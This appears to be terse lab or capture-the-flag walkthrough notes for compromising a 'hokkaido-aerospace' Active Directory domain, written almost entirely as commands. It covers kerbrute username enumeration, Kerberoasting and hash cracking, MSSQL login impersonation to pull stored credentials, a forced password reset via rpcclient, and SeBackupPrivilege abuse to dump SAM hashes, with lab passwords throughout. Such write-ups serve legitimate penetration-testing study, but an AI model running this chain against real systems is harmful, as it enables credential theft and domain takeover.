First tried to run crackmapexec for smb, tried ldapsearch, tried windapsearch, enum4linux but nothing found interesting, so i decided to brute force for username using kerbrute

kerbrute  userenum -d hokkaido-aerospace.com --dc 192.168.208.40 /usr/share/wordlists/SecLists/Usernames/xato-net-10-million-usernames.txt -t 100

./kerbrute_linux_amd64 userenum --dc 192.168.94.135 -d haero usernames.txt

## 4. Kerberoasting

impacket-GetUserSPNs  -dc-ip  192.168.208.40 hokkaido-aerospace.com/discovery:Start123! -request

john -w=rockyou.txt hashes.kerberoast

## 5. SYSVOL Enumeration

smbclient \\192.168.94.135\sysvol -U haero/info  
cat password_reset.txt

➡ creds: `discovery : Start123!`

## 6. MSSQL Access

mssqlclient.py 'hokkaido-aerospace.com/discovery':'Start123!'@192.168.94.135 -windows-auth

---

## 7. MSSQL Priv Esc (Impersonation)

SELECT distinct b.name FROM sys.server_permissions a   
INNER JOIN sys.server_principals b   
ON a.grantor_principal_id = b.principal_id   
WHERE a.permission_name = 'IMPERSONATE';  
  
EXECUTE AS LOGIN = 'hrappdb-reader';  
use hrappdb;  
  
SELECT * FROM hrappdb.INFORMATION_SCHEMA.TABLES;  
select * from sysauth;

➡ creds: `hrapp-service : Untimed$Runny`

## 8. Validate + BloodHound

bloodhound-python -u "hrapp-service" -p 'Untimed$Runny' -d hokkaido-aerospace.com -c all --zip -ns 192.168.208.40

We can see hrapp-service has genericWrite Permission To Hazel.Green user which is tier2admin

## 9. (GenericWrite → Hazel)
targetedKerberoast.py -v -d 'hokkaido-aerospace.com' -u 'hrapp-service' -p 'Untimed$Runny' --dc-ip 192.168.208.40

rpcclient -N 192.168.208.40 -U 'hazel.green%haze1988'  
$> setuserinfo2 MOLLY.SMITH 23 'Password123!' _/ rdp


# priv 
We have SeBackupPrivilege so lets copy sam and system file to temp folder.
cd C:\temp
reg save hklm\sam sam
reg save hklm\system system

impacket-secretsdump -system system -sam sam local